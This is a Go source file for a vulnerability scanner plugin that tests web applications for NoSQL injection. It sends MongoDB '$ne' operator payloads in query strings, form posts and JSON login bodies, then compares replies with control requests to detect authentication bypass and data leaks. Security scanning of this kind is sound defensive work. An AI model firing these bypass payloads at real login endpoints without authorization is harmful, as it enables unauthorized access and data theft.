package nosqliengine

import (
	"DORM/models"
	"fmt"
	"io"
	"net/http"
	"net/url"
	"regexp"
	"strings"
)

// ============================================================
//  NoSQL INJECTION ENGINE — v3.0 "Mongo Mayhem"
//  $ne · JSON Body · $where RCE · $regex · CouchDB · SSJS
// ============================================================

type NoSQLPlugin struct{}

func (p *NoSQLPlugin) Name() string { return "NoSQL Injection (Mongo Mayhem v2)" }

func (p *NoSQLPlugin) Run(rc *models.RunContext, target models.ScanTarget) *models.Vulnerability {
	if !models.IsWebPort(target.Port) {
		return nil
	}

	client := rc.Client()
	baseURL := models.GetURL(target, "")

	endpoints := []string{"/login", "/api/users", "/search", "/products", "/api/find", "/", "/api/login", "/auth"}
	params := []string{"user", "username", "u", "search", "q", "id", "token", "code", "password", "email"}
	endpoints = models.LiveEndpoints(rc, client, target, endpoints) // the GET phases' guessed paths the target serves

	// ══════════════════════════════════════════════════════════════════════
	// PHASE 1 — GET $ne Operator Injection
	// ══════════════════════════════════════════════════════════════════════
	for _, ep := range endpoints {
		for _, param := range params {
			targetURL := baseURL + ep

			// Baseline
			reqBase, _ := http.NewRequest("GET", targetURL, nil)
			qBase := reqBase.URL.Query()
			qBase.Add(param, "dorm_random_value_9999")
			reqBase.URL.RawQuery = qBase.Encode()
			respBase, err := client.Do(reqBase)
			if err != nil {
				continue
			}
			bodyBase, _ := io.ReadAll(io.LimitReader(respBase.Body, 65536))
			_ = respBase.Body.Close()
			lenBase := len(bodyBase)
			codeBase := respBase.StatusCode

			// $ne attack
			attackQuery := fmt.Sprintf("%s[$ne]=dorm_random_value_9999", param)
			fullAttackURL := fmt.Sprintf("%s?%s", targetURL, attackQuery)
			reqAttack, _ := http.NewRequest("GET", fullAttackURL, nil)
			respAttack, err := client.Do(reqAttack)
			if err != nil {
				continue
			}
			bodyAttack, _ := io.ReadAll(io.LimitReader(respAttack.Body, 65536))
			_ = respAttack.Body.Close()
			lenAttack := len(bodyAttack)
			codeAttack := respAttack.StatusCode

			// The same request with an operator that does not exist: a page
			// that ignores the parameter, or only stumbles over its plain
			// value, answers both alike.
			same := func() bool {
				ctl, err := client.Get(fmt.Sprintf("%s?%s", targetURL, noOperator(attackQuery)))
				if err != nil {
					return true
				}
				ctlLen := len(models.ReadBody(ctl, 65536))
				return ctl.StatusCode == codeAttack && ctlLen > lenAttack-200
			}

			if codeBase != 200 && codeAttack == 200 && !same() {
				return &models.Vulnerability{
					Target:   target,
					Name:     "NoSQL Injection (Operator: $ne — Auth Bypass)",
					Severity: "HIGH",
					CVSS:     8.2,
					Description: fmt.Sprintf(
						"Authentication bypassed with MongoDB '$ne' operator.\nParam: %s\nBaseline: HTTP %d → Attack: HTTP %d",
						param, codeBase, codeAttack,
					),
					Solution:  "Enforce user inputs as string instead of object. Implement input type validation.",
					Reference: "OWASP NoSQL Injection / CWE-943",
				}
			}

			if lenAttack > (lenBase+200) && !same() {
				return &models.Vulnerability{
					Target:   target,
					Name:     "NoSQL Injection ($ne Data Leak)",
					Severity: "HIGH",
					CVSS:     7.5,
					Description: fmt.Sprintf(
						"Response size increased significantly with '$ne' operator — data leak detected.\nParam: %s\nBaseline: %d bytes → Attack: %d bytes",
						param, lenBase, lenAttack,
					),
					Solution:  "Implement input type validation. Filter operator injections.",
					Reference: "CWE-943: Improper Neutralization in Data Query Logic",
				}
			}
		}
	}

	// ══════════════════════════════════════════════════════════════════════
	// PHASE 2 — JSON Body Injection (POST application/json)
	// ══════════════════════════════════════════════════════════════════════
	jsonResult := RunMongoJSONInjection(client, baseURL, target)
	if jsonResult != nil {
		return jsonResult
	}

	// ══════════════════════════════════════════════════════════════════════
	// PHASE 3 — POST Form Injection (user[$ne]=x)
	// ══════════════════════════════════════════════════════════════════════
	formResult := runFormInjection(client, baseURL, target)
	if formResult != nil {
		return formResult
	}

	// ══════════════════════════════════════════════════════════════════════
	// PHASE 4 — $where JavaScript Time-Based
	// ══════════════════════════════════════════════════════════════════════
	timeResult := RunTimeBased(client, baseURL, target)
	if timeResult != nil {
		return timeResult
	}

	// ══════════════════════════════════════════════════════════════════════
	// PHASE 5 — $regex Data Leak Detection
	// ══════════════════════════════════════════════════════════════════════
	regexResult := RunRegexLeak(client, baseURL, target)
	if regexResult != nil {
		return regexResult
	}

	// ══════════════════════════════════════════════════════════════════════
	// PHASE 6 — Time-Based Boolean (GET)
	// ══════════════════════════════════════════════════════════════════════
	boolResult := runTimeBasedBoolean(client, baseURL, target, endpoints, params)
	if boolResult != nil {
		return boolResult
	}

	// ══════════════════════════════════════════════════════════════════════
	// PHASE 7 — CouchDB Unauthorized Access
	// ══════════════════════════════════════════════════════════════════════
	couchResult := RunCouchProbe(client, baseURL, target)
	if couchResult != nil {
		return couchResult
	}

	// ══════════════════════════════════════════════════════════════════════
	// PHASE 8 — Spider POST Integration
	// ══════════════════════════════════════════════════════════════════════
	spiderResult := runSpiderIntegration(client, target)
	if spiderResult != nil {
		return spiderResult
	}

	return nil
}

// runFormInjection tests POST form-encoded NoSQL injection.
func runFormInjection(client *http.Client, baseURL string, target models.ScanTarget) *models.Vulnerability {
	formEndpoints := []string{"/login", "/api/login", "/auth", "/signin"}
	formParams := []string{"username", "user", "email", "password", "pass"}
	client = models.AsksOnlyClient(client) // wrong logins

	for _, ep := range formEndpoints {
		targetURL := baseURL + ep
		for _, param := range formParams {
			// Baseline
			baseData := url.Values{}
			baseData.Set("username", "invalid_user_x9")
			baseData.Set("password", "invalid_pass_x9")
			baseReq, _ := http.NewRequest("POST", targetURL, strings.NewReader(baseData.Encode()))
			baseReq.Header.Set("Content-Type", "application/x-www-form-urlencoded")
			baseResp, err := client.Do(baseReq)
			if err != nil {
				continue
			}
			_ = baseResp.Body.Close()
			baseCode := baseResp.StatusCode

			// Attack: user[$ne]=invalid_dorm
			attackData := url.Values{}
			attackData.Set(param+"[$ne]", "invalid_dorm_x9")
			attackData.Set("password[$ne]", "invalid_dorm_x9")
			attackReq, _ := http.NewRequest("POST", targetURL, strings.NewReader(attackData.Encode()))
			attackReq.Header.Set("Content-Type", "application/x-www-form-urlencoded")
			attackResp, err := client.Do(attackReq)
			if err != nil {
				continue
			}
			_ = attackResp.Body.Close()
			attackCode := attackResp.StatusCode

			if baseCode != 200 && attackCode == 200 {
				ctlData := url.Values{}
				ctlData.Set(noOperator(param+"[$ne]"), "invalid_dorm_x9")
				ctlData.Set(noOperator("password[$ne]"), "invalid_dorm_x9")
				ctl, err := client.Post(targetURL, "application/x-www-form-urlencoded", strings.NewReader(ctlData.Encode()))
				if err != nil {
					continue
				}
				_ = ctl.Body.Close()
				if ctl.StatusCode == 200 {
					continue // any object gets through: the operator did nothing
				}
				return &models.Vulnerability{
					Target:   target,
					Name:     "NoSQL Injection (POST Form — $ne Operator)",
					Severity: "CRITICAL",
					CVSS:     9.1,
					Description: fmt.Sprintf(
						"Auth bypass via '$ne' operator in form-encoded POST body.\nEndpoint: %s\nPayload: %s[$ne]=invalid_dorm_x9",
						targetURL, param,
					),
					Solution:  "Validate input types server-side; use `is_string()` in PHP, `typeof` in Node.js.",
					Reference: "OWASP NoSQL Injection",
				}
			}
		}
	}
	return nil
}

// runTimeBasedBoolean tests time-based boolean NoSQL injection via GET.
func runTimeBasedBoolean(client *http.Client, baseURL string, target models.ScanTarget, endpoints, params []string) *models.Vulnerability {
	return RunTimeBasedBoolean(client, baseURL, target, endpoints, params)
}

// runSpiderIntegration tests spider-discovered POST endpoints for NoSQL injection.
func runSpiderIntegration(client *http.Client, target models.ScanTarget) *models.Vulnerability {
	key := "endpoints_" + target.IP
	existing, ok := models.SharedData.Load(key)
	if !ok {
		return nil
	}

	jsonPayloads := GetJSONPayloads()
	spiderEndpoints := existing.([]models.Endpoint)

	for _, ep := range spiderEndpoints {
		if ep.Method == "POST" {
			// Control: the same login with plain wrong credentials. Only an
			// injection response that logs in where this one does not is
			// proof; a page that answers both the same way (a form login
			// that never reads JSON, an API with one fixed reply) is not.
			ctl, err := client.Post(ep.URL, "application/json", strings.NewReader(controlLoginBody))
			if err != nil {
				continue
			}
			ctlBody := models.ReadBody(ctl, 65536)

			for _, pl := range jsonPayloads[:min(len(jsonPayloads), 2)] {
				resp, err := client.Post(ep.URL, "application/json", strings.NewReader(pl.Body))
				if err != nil {
					continue
				}
				body := models.ReadBody(resp, 65536)

				if loginBypassed(ctl, ctlBody, resp, body) {
					none, err := client.Post(ep.URL, "application/json", strings.NewReader(noOperator(pl.Body)))
					if err != nil || loginBypassed(ctl, ctlBody, none, models.ReadBody(none, 65536)) {
						continue
					}
					return &models.Vulnerability{
						Target:   target,
						Name:     "NoSQL Injection (Spider-Discovered POST Endpoint)",
						Severity: "CRITICAL",
						CVSS:     9.1,
						Description: fmt.Sprintf(
							"JSON NoSQL injection succeeded on spider-discovered POST endpoint.\nURL: %s\nPayload: %s",
							ep.URL, pl.Body,
						),
						Solution:  "Filter MongoDB operators in all JSON inputs.",
						Reference: "OWASP NoSQL Injection",
					}
				}
			}
		}
	}
	return nil
}

// noOperator turns the MongoDB operators in a payload into names MongoDB does
// not know: the control that shows whether the operator made the difference.
func noOperator(payload string) string {
	return strings.ReplaceAll(payload, "$", "dorm_")
}

// controlLoginBody is a login with ordinary, certainly wrong credentials:
// the same shape as the operator payloads, no operators.
const controlLoginBody = `{"username": "dorm_no_such_user", "password": "dorm_wrong_password"}`

// authKeyRe matches a JSON key that carries a credential in a login reply.
var authKeyRe = regexp.MustCompile(`(?i)"(access_?token|refresh_?token|id_?token|auth_?token|token|jwt|session_?id|sid)"\s*:\s*"[^"]`)

// loginBypassed reports whether the operator payload got a login the
// control credentials did not: the control fails (4xx) where the payload
// succeeds, the payload gets a credential field or a session cookie the
// control does not, or the two are redirected to different places.
func loginBypassed(ctl *http.Response, ctlBody string, inj *http.Response, injBody string) bool {
	if inj.StatusCode >= 400 {
		return false
	}
	if ctl.StatusCode >= 400 {
		return true
	}
	if authKeyRe.MatchString(injBody) && !authKeyRe.MatchString(ctlBody) {
		return true
	}
	ctlCookies := map[string]bool{}
	for _, c := range ctl.Cookies() {
		ctlCookies[c.Name] = true
	}
	for _, c := range inj.Cookies() {
		if !ctlCookies[c.Name] {
			return true
		}
	}
	if inj.StatusCode/100 == 3 && ctl.StatusCode/100 == 3 &&
		inj.Header.Get("Location") != ctl.Header.Get("Location") {
		return true
	}
	return false
}

func min(a, b int) int {
	if a < b {
		return a
	}
	return b
}
